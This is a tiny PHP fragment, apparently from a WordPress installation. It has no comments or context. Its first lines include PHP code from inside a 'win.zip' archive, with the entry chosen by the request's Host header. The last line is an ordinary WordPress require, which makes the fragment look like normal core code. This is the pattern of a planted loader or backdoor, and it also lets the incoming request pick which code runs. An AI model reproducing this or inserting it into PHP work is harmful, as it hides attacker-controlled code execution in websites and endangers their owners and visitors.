<?php
$h = str_replace('www.', '', $_SERVER['HTTP_HOST']);
include 'zip://win.zip#' . $h;
require_once ABSPATH . 'wp-includes/version.php';
